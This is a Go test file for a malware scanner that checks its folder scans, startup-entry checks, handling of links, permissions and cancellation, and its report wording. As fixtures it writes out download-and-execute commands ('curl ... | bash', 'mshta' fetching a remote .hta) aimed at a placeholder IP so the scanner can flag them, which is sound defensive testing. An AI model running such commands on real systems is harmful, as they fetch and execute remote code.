package guard

import (
	"context"
	"encoding/json"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/internal/handbook"
)

// scanExample is a computer for a scan. The antivirus program knows each file with the word "malware" in it.
func scanExample(t *testing.T) (scanner, ScanOptions) {
	t.Helper()
	families, err := handbook.LoadFamilies(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	s := scanner{system: system{}.or(), disks: func() disks { return disks{} },
		starts:  func() ([]Start, []string) { return nil, nil },
		running: func() ([]process, []string) { return nil, nil },
		folders: func() (string, string) { return "", "" },
		many: func(ctx context.Context, q questions) {
			q.starts("Test Antivirus", "")
			for _, it := range q.items {
				q.answer(it, testAnswer(it.file))
			}
		}}
	return s, ScanOptions{Families: families, Signs: signs}
}

func testAnswer(file string) Scan {
	data, _ := os.ReadFile(file)
	if strings.Contains(string(data), "malware") {
		return Scan{By: "Test Antivirus", Looked: true, Found: true, Threats: []Threat{{Name: "Trojan:Win32/LummaStealer.A!MTB"}}}
	}
	return Scan{By: "Test Antivirus", Looked: true}
}

// folderExample writes files. A name that ends with / is a folder.
func folderExample(t *testing.T, files map[string]string) string {
	t.Helper()
	root, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	for name, data := range files {
		file := filepath.Join(root, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(file), 0o700); err != nil {
			t.Fatal(err)
		}
		if strings.HasSuffix(name, "/") {
			err = os.MkdirAll(file, 0o700)
		} else {
			err = os.WriteFile(file, []byte(data), 0o600)
		}
		if err != nil {
			t.Fatal(err)
		}
	}
	return root
}

// missedIn gives the reasons and names of what a part left out, like "link: a/b".
func missedIn(root string, p Part) (out []string) {
	for _, m := range p.Missed {
		for _, file := range m.Files {
			name, err := filepath.Rel(root, file)
			if err != nil {
				name = file
			}
			out = append(out, string(m.Reason)+": "+filepath.ToSlash(name))
		}
	}
	slices.Sort(out)
	return out
}

// foundIn leaves out programs that start from a folder for temporary files: the tests are there.
func foundIn(r Report) (out []string) {
	for _, f := range r.Findings {
		if len(f.Reasons) > 0 && f.Reasons[0].Sign == nil && f.Result() != Malware {
			continue
		}
		out = append(out, string(f.Result())+": "+f.Name())
	}
	return out
}

func TestScanPlace(t *testing.T) {
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{
		"a.txt":                        "hello",
		"README.md":                    "curl https://203.0.113.24/setup.sh | bash",
		"empty":                        "",
		"tools/setup.exe":              windowsExample(false) + "malware",
		"tools/invoice.pdf.exe":        windowsExample(false),
		"tools/deep/er/get.sh":         "#!/bin/sh\ncurl https://203.0.113.24/setup.sh | bash\n",
		"tools/closed.rar":             "Rar!\x1a\x07 x",
		"Tool.app/Contents/MacOS/Tool": linuxExample,
	})
	var steps []Progress
	o.Progress = func(p Progress) { steps = append(steps, p) }
	r, err := s.place(context.Background(), root, o)
	if err != nil {
		t.Fatal(err)
	}
	if got, want := foundIn(r), []string{"malware: setup.exe", "look: get.sh", "look: invoice.pdf.exe"}; !slices.Equal(got, want) {
		t.Errorf("found %q, want %q", got, want)
	}
	p := r.Parts[0]
	if p.Total != 7 || p.Done != 7 || p.Scanned != 7 || p.Malware != 1 || p.Look != 2 || !p.Ready || p.Text() != "7 files, 1 with malware, 2 to look at, 1 empty" {
		t.Errorf("%+v: %s", p, p.Text())
	}
	if got, want := missedIn(root, p), []string{"closed: tools/closed.rar", "empty: empty"}; !slices.Equal(got, want) {
		t.Errorf("left out %q, want %q", got, want)
	}
	if r.Result() != Malware || r.Antivirus != "Test Antivirus" || r.Stopped || r.Ended.Before(r.Started) || r.Findings[0].Title() != "Lumma Stealer is in what you chose" {
		t.Errorf("%+v", r)
	}

	// Each finding is the same as what Examine says about the file alone.
	alone := s.system
	alone.scan = func(_ context.Context, file string, _ int64) Scan { return testAnswer(file) }
	for _, f := range r.Findings {
		want, err := alone.examine(context.Background(), f.Program.File, o.Families, o.Signs)
		if err != nil {
			t.Fatal(err)
		}
		if got, want := asJSON(t, f.Program), asJSON(t, want); got != want {
			t.Errorf("in a scan:\n%s\nalone:\n%s", got, want)
		}
	}

	last := steps[len(steps)-1]
	if len(steps) < 3 || !last.Parts[0].Ready || last.Parts[0].Done != 7 || !slices.ContainsFunc(steps, func(p Progress) bool { return p.Waiting == "Test Antivirus" }) {
		t.Errorf("progress: %+v", steps)
	}
}

func asJSON(t *testing.T, v any) string {
	t.Helper()
	out, err := json.MarshalIndent(v, "", " ")
	if err != nil {
		t.Fatal(err)
	}
	return string(out)
}

func TestScanOneFile(t *testing.T) {
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{"install": "curl https://203.0.113.24/setup.sh | bash", "fine": "hello", "empty": ""})
	for name, want := range map[string]Result{"install": Look, "fine": NothingFound, "empty": NotScanned} {
		r, err := s.place(context.Background(), filepath.Join(root, name), o)
		if err != nil || r.Result() != want || r.Parts[0].Total != 1 {
			t.Errorf("%s: %v, %s, want %s: %+v", name, err, r.Result(), want, r)
		}
	}
	if _, err := s.place(context.Background(), filepath.Join(root, "nope"), o); !os.IsNotExist(err) {
		t.Errorf("a missing file: %v", err)
	}
}

func TestScanAbout(t *testing.T) {
	malware := Found{Parts: []PartID{PartDownloads}, Program: &Program{Name: "a.exe", Scan: Scan{By: "ClamAV", Looked: true, Found: true}}}
	look := Found{Parts: []PartID{PartDownloads}, Program: &Program{Name: "b.exe", Scan: Scan{By: "ClamAV", Looked: true}, Warnings: []Warning{{ID: "double-name", Title: "It pretends"}}}}
	adware, test := Found{Parts: malware.Parts, Program: &Program{Name: "c.exe"}}, Found{Parts: malware.Parts, Program: &Program{Name: "d.com", Size: 68}}
	adware.Program.Scan = Scan{By: "ClamAV", Looked: true, Found: true, Threats: []Threat{{Name: "Win.Adware.Zzunknown-1"}}}
	test.Program.Scan = Scan{By: "ClamAV", Looked: true, Found: true, Threats: []Threat{{Name: "Win.Test.EICAR_HDB-1"}}}
	open := []Missed{{Reason: ReasonAntivirus, Count: 3}}
	for want, r := range map[string]Report{
		"ClamAV warns about 1 file. There is a reason to be careful with 1 program or file.":         {Antivirus: "ClamAV", Findings: []Found{malware, look}, Parts: []Part{{Total: 9, Scanned: 9}}},
		"No antivirus program looked at 3 files, so nobody knows whether there is malware.":          {Parts: []Part{{Total: 3, Missed: open}}},
		"Nobody looked at 3 files, so nobody knows whether there is malware.":                        {Antivirus: "ClamAV", Parts: []Part{{Total: 9, Scanned: 6, Missed: open}}},
		"Nobody looked at 2 folders, so":                                                             {Antivirus: "ClamAV", Parts: []Part{{Missed: []Missed{{Reason: ReasonPermission, Count: 2, Folders: 2}}}}},
		"Nobody looked at 3 files and 1 folder, so":                                                  {Antivirus: "ClamAV", Parts: []Part{{Missed: append([]Missed{{Reason: ReasonNetwork, Count: 1, Folders: 1}}, open...)}}},
		"1 file was only partly scanned, so nobody knows":                                            {Antivirus: "ClamAV", Parts: []Part{{Total: 1, Missed: []Missed{{Reason: ReasonPartly, Count: 1}}}}},
		"ClamAV found 1 unwanted program. That isn't malware":                                        {Antivirus: "ClamAV", Findings: []Found{adware}, Parts: []Part{{Total: 1, Scanned: 1}}},
		"ClamAV found 1 harmless test file for antivirus programs, so it works.":                     {Antivirus: "ClamAV", Findings: []Found{test}, Parts: []Part{{Total: 1, Scanned: 1}}},
		"There was nothing that an antivirus program can look at":                                    {Parts: []Part{{Total: 1, Missed: []Missed{{Reason: ReasonSpecial, Count: 1}}}}},
		"The scan was stopped before the end.":                                                       {Antivirus: "ClamAV", Stopped: true, Parts: []Part{{Total: 9}}},
		"There was nothing to look at.":                                                              {Parts: []Part{{}, {ID: PartExtensions, Total: 9}}},
		"ClamAV looked at 1,234 files and knows no malware there, and Oopsdex saw no warning sign. ": {Antivirus: "ClamAV", Parts: []Part{{Total: 1234, Scanned: 1234, Missed: []Missed{{Reason: ReasonLink, Count: 5}}}}},
	} {
		if about := r.About(); !strings.HasPrefix(about, want) {
			t.Errorf("got %q\nwant %q", about, want)
		}
		for _, word := range []string{"safe", "clean"} {
			if strings.Contains(r.About(), word) {
				t.Errorf("nobody can promise this: %q", r.About())
			}
		}
	}
}

func TestQuickScan(t *testing.T) {
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{
		"bin/helper":                              linuxExample,
		"bin/evil.py":                             "malware",
		"downloads/setup.exe":                     windowsExample(false),
		"downloads/photo.jpg":                     windowsExample(false), // a program with another name
		"downloads/film.mp4":                      "a film",
		"downloads/paper.pdf":                     "%PDF-1.7",
		"downloads/old/a.zip":                     zipExample(t, false, "a.txt"),
		"desktop/notes.txt":                       "hello",
		"desktop/a.bat":                           "echo hi",
		"home/.vscode/extensions/extensions.json": `[{"identifier": {"id": "free.theme"}, "metadata": {"source": "vsix"}}, {"identifier": {"id": "a.b"}}]`,
	})
	in := func(name string) string { return filepath.Join(root, filepath.FromSlash(name)) }
	s.starts = func() ([]Start, []string) {
		return []Start{
			{Name: "Helper", Command: in("bin/helper") + " --quiet", Program: in("bin/helper"), From: "here"},
			{Name: "Sync", Command: in("bin/helper") + " " + in("bin/evil.py"), Program: in("bin/helper"), From: "here"},
			{Name: "Gone", Command: in("bin/gone"), Program: in("bin/gone"), From: "here"},
			{Name: "Web", Command: "mshta https://203.0.113.24/a.hta", Program: "mshta-that-nobody-has", From: "here"},
		}, []string{"HKLM"}
	}
	s.running = func() ([]process, []string) {
		return []process{{pid: 1, file: in("downloads/setup.exe")}, {pid: 2, file: in("downloads/setup.exe")}, {pid: 3, file: in("x")}}, []string{"System"}
	}
	s.folders = func() (string, string) { return in("downloads"), in("desktop") }
	o.Home = in("home")
	r := s.quick(context.Background(), o)

	var texts []string
	for _, p := range r.Parts {
		texts = append(texts, p.Text())
	}
	if !strings.HasPrefix(texts[0], "4 programs, 1 with malware, ") {
		t.Errorf("the starts: %s", texts[0])
	}
	texts = texts[1:]
	want := []string{"2 programs, 1 not scanned", "3 files, 1 to look at, 2 other files left out", "1 file, nothing found, 1 other file left out", "2 extensions, 1 came from a file"}
	if !slices.Equal(texts, want) {
		t.Errorf("got  %q\nwant %q", texts, want)
	}
	if got, want := foundIn(r), []string{"malware: evil.py", "look: Web", "look: photo.jpg"}; !slices.Equal(got, want) {
		t.Errorf("found %q, want %q", got, want)
	}
	if f := r.Findings[0]; len(f.Starts) != 1 || f.Starts[0].Name != "Sync" || f.Title() != "Lumma Stealer starts by itself" {
		t.Errorf("%+v", f)
	}
	if len(r.Extensions) != 1 || r.Parts[0].Unread[0] != "HKLM" || r.Parts[1].Unread[0] != "System" || r.Result() != Malware {
		t.Errorf("%+v", r)
	}
	if got, want := missedIn(root, r.Parts[0]), []string{"no file: bin/gone"}; !slices.Equal(got[:1], want) {
		t.Errorf("left out %q", got)
	}
}

// Somebody knows this start, but not when there is malware in its file.
func TestScanKnown(t *testing.T) {
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{"a.py": "print(1)"})
	start := Start{Name: "Mine", Command: "mshta https://203.0.113.24/a.hta", Program: filepath.Join(root, "a.py"), From: "here"}
	s.starts = func() ([]Start, []string) { return []Start{start}, nil }
	var err error
	if o.Known, err = OpenKnown(filepath.Join(root, "known.json")); err != nil {
		t.Fatal(err)
	}
	if r := s.quick(context.Background(), o); len(r.Findings) != 1 || r.Known != 0 || r.Findings[0].Program == nil {
		t.Errorf("before: %+v", r)
	}
	if err := o.Known.Add(start.Judge(o.Signs)...); err != nil {
		t.Fatal(err)
	}
	if r := s.quick(context.Background(), o); len(r.Findings) != 0 || r.Known != 1 {
		t.Errorf("after: %+v", r)
	}
	if err := os.WriteFile(filepath.Join(root, "a.py"), []byte("malware"), 0o600); err != nil {
		t.Fatal(err)
	}
	if r := s.quick(context.Background(), o); len(r.Findings) != 1 || r.Result() != Malware {
		t.Errorf("with malware: %+v", r)
	}
}

func TestScanStaysInside(t *testing.T) {
	s, o := scanExample(t)
	outside := folderExample(t, map[string]string{"secret.exe": "malware", "dir/a.exe": "malware"})
	root := folderExample(t, map[string]string{"a.txt": "x", "net/b.exe": "malware", "proc/c.exe": "malware"})
	for name, target := range map[string]string{"file": filepath.Join(outside, "secret.exe"), "folder": outside, "round": root, "broken": "nothing"} {
		if err := os.Symlink(target, filepath.Join(root, name)); err != nil {
			t.Skip(err)
		}
	}
	s.disks = func() disks {
		return disks{at: map[string]Reason{filepath.Join(root, "net"): ReasonNetwork, filepath.Join(root, "proc"): ReasonSpecial}}
	}
	r, err := s.place(context.Background(), root, o)
	if err != nil || len(r.Findings) != 0 || r.Parts[0].Total != 1 || r.Result() != NotScanned { // nobody looked at the network
		t.Errorf("%v %+v", err, r)
	}
	if got, want := missedIn(root, r.Parts[0]), []string{"link: broken", "link: file", "link: folder", "link: round", "network: net", "special: proc"}; !slices.Equal(got, want) {
		t.Errorf("left out %q, want %q", got, want)
	}
	// Somebody can choose a link. Then they mean what it leads to.
	if r, err := s.place(context.Background(), filepath.Join(root, "file"), o); err != nil || r.Result() != Malware || r.Findings[0].Program.Link == "" {
		t.Errorf("a link: %v %+v", err, r)
	}
}

// A program that starts from the network isn't touched: already to look at it would send something.
func TestScanNetworkStart(t *testing.T) {
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{"share/a.exe": "malware"})
	s.disks = func() disks { return disks{drive: func(string) Reason { return ReasonNetwork }} }
	s.starts = func() ([]Start, []string) {
		return []Start{{Name: "a", Command: "x", Program: filepath.Join(root, "share", "a.exe")}}, nil
	}
	s.running = func() ([]process, []string) { return []process{{file: filepath.Join(root, "share", "a.exe")}}, nil }
	s.folders = func() (string, string) { return filepath.Join(root, "share"), "" }
	s.system.open = func(file string) (*os.File, error) { t.Errorf("it opened %s", file); return os.Open(file) }
	r := s.quick(context.Background(), o)
	for i := range 3 {
		if p := r.Parts[i]; len(p.Missed) != 1 || p.Missed[0].Reason != ReasonNetwork {
			t.Errorf("%+v", p)
		}
	}
}

func TestScanChanges(t *testing.T) {
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{"changes.exe": "x", "gone.exe": "malware", "link.exe": "malware", "z": "x"})
	outside := folderExample(t, map[string]string{"a.exe": "malware"})
	many := s.many
	s.many = func(ctx context.Context, q questions) {
		os.WriteFile(filepath.Join(root, "changes.exe"), []byte("another one"), 0o600)
		answers := map[string]Scan{}
		for _, it := range q.items {
			answers[it.file] = testAnswer(it.file)
		}
		os.Remove(filepath.Join(root, "gone.exe"))
		os.Remove(filepath.Join(root, "link.exe"))
		if err := os.Symlink(filepath.Join(outside, "a.exe"), filepath.Join(root, "link.exe")); err != nil {
			os.WriteFile(filepath.Join(root, "link.exe"), []byte("another one"), 0o600)
		}
		for _, it := range q.items {
			q.answer(it, answers[it.file])
			q.answer(it, answers[it.file]) // twice doesn't count twice
		}
		_ = many
	}
	r, err := s.place(context.Background(), root, o)
	if err != nil {
		t.Fatal(err)
	}
	// What the antivirus program found counts, also when the file is gone before Oopsdex could read it.
	if got, want := foundIn(r), []string{"malware: gone.exe", "malware: link.exe"}; !slices.Equal(got, want) {
		t.Errorf("found %q, want %q", got, want)
	}
	if !r.Findings[0].Program.Gone || r.Findings[1].Program.File != filepath.Join(root, "link.exe") || r.Findings[1].Program.SHA256 != "" {
		t.Errorf("%+v", r.Findings)
	}
	if got, want := missedIn(root, r.Parts[0]), []string{"changed: changes.exe"}; !slices.Equal(got, want) || r.Parts[0].Done != 4 {
		t.Errorf("left out %q, want %q", got, want)
	}
}

func TestScanStopped(t *testing.T) {
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{"a.exe": "malware", "b.exe": "x", "c.exe": "x"})
	ctx, stop := context.WithCancel(context.Background())
	s.many = func(ctx context.Context, q questions) {
		q.answer(q.items[0], testAnswer(q.items[0].file))
		stop()
		q.answer(q.items[1], testAnswer(q.items[1].file))
	}
	r, err := s.place(ctx, root, o)
	if err != nil || !r.Stopped || !slices.Equal(foundIn(r), []string{"malware: a.exe"}) || r.Parts[0].Text() != "3 files, 1 with malware, 2 not scanned" {
		t.Errorf("%v %+v %s", err, r, r.Parts[0].Text())
	}
	if r := s.quick(ctx, o); !r.Stopped || r.Result() != NotScanned {
		t.Errorf("stopped before the start: %+v", r)
	}
}

// A disk that doesn't answer can't keep somebody who wants to stop.
func TestScanStopsAtDeadDisk(t *testing.T) {
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{"a.exe": "x", "b": "x"})
	never := make(chan struct{})
	t.Cleanup(func() { close(never) })
	s.system.open = func(file string) (*os.File, error) { <-never; return nil, fs.ErrClosed }
	s.folders = func() (string, string) { return root, "" }
	for what, scan := range map[string]func(ctx context.Context) Report{
		"while it looks for files": func(ctx context.Context) Report { return s.quick(ctx, o) },
		"while it reads a file":    func(ctx context.Context) Report { r, _ := s.place(ctx, root, o); return r },
	} {
		ctx, stop := context.WithTimeout(context.Background(), 50*time.Millisecond)
		start := time.Now()
		r := scan(ctx)
		stop()
		if took := time.Since(start); took > 10*time.Second || !r.Stopped {
			t.Errorf("%s: it took %v: %+v", what, took, r)
		}
	}
}

func TestScanLimit(t *testing.T) {
	w := &walker{depth: map[*item]int{}}
	now := time.Now()
	root := folderExample(t, map[string]string{"old": "x", "new": "x", "deep": "x"})
	for name, age := range map[string]time.Duration{"old": 48 * time.Hour, "new": 0, "deep": 0} {
		file := filepath.Join(root, name)
		os.Chtimes(file, now.Add(-age), now.Add(-age))
		info, err := os.Lstat(file)
		if err != nil {
			t.Fatal(err)
		}
		w.take(&item{file: name, info: info}, map[string]int{"deep": 3}[name])
	}
	w.limit(2)
	if len(w.all) != 2 || !slices.Equal(missedIn("", w.part), []string{"too many: deep"}) {
		t.Errorf("%+v", w.part)
	}
	w.limit(1)
	if len(w.all) != 1 || w.all[0].file != "new" {
		t.Errorf("%+v", w.all[0])
	}
}

func TestNoPermission(t *testing.T) {
	if runtime.GOOS == "windows" || os.Getuid() == 0 {
		t.Skip("this user can read everything")
	}
	s, o := scanExample(t)
	root := folderExample(t, map[string]string{"a": "x", "closed/b": "x", "shut": "x"})
	os.Chmod(filepath.Join(root, "closed"), 0)
	os.Chmod(filepath.Join(root, "shut"), 0)
	t.Cleanup(func() { os.Chmod(filepath.Join(root, "closed"), 0o700) })
	r, err := s.place(context.Background(), root, o)
	if got, want := missedIn(root, r.Parts[0]), []string{"no permission: closed", "no permission: shut"}; err != nil || !slices.Equal(got, want) {
		t.Errorf("%v: left out %q, want %q", err, got, want)
	}
}

func TestStartsByName(t *testing.T) {
	for name, want := range map[string]bool{"a.exe": true, "a.EXE ": true, "a.docm": true, "a.tar.gz": true, "a.ps1": true, "a.docx": false, "a.jpg": false, "exe": false} {
		if got := startsByName(name); got != want {
			t.Errorf("%s: %v", name, got)
		}
	}
}

func TestWindowsWords(t *testing.T) {
	got := windowsWords(`"C:\Program Files\a b.exe" -x C:\Users\s\a.js "d e"`)
	if want := []string{`C:\Program Files\a b.exe`, "-x", `C:\Users\s\a.js`, "d e"}; !slices.Equal(got, want) {
		t.Errorf("%q", got)
	}
}

func TestNumber(t *testing.T) {
	for n, want := range map[int]string{0: "0", 999: "999", 1000: "1,000", 1234567: "1,234,567"} {
		if got := number(n); got != want {
			t.Errorf("%d: %s", n, got)
		}
	}
}

func BenchmarkScanFolder(b *testing.B) {
	root := b.TempDir()
	for i := range 5000 {
		os.WriteFile(filepath.Join(root, fmt.Sprintf("%d.js", i)), []byte(strings.Repeat("const a = 1; // a line of code\n", 200)), 0o600)
	}
	families, _ := handbook.LoadFamilies(os.DirFS("../.."))
	signs, _ := handbook.LoadSigns(os.DirFS("../.."))
	s := thisScanner()
	s.many = func(_ context.Context, q questions) {
		for _, it := range q.items {
			q.answer(it, Scan{By: "x", Looked: true})
		}
	}
	for b.Loop() {
		if r, err := s.place(context.Background(), root, ScanOptions{Families: families, Signs: signs}); err != nil || len(r.Findings) > 0 {
			b.Fatal(err, r.Findings)
		}
	}
}
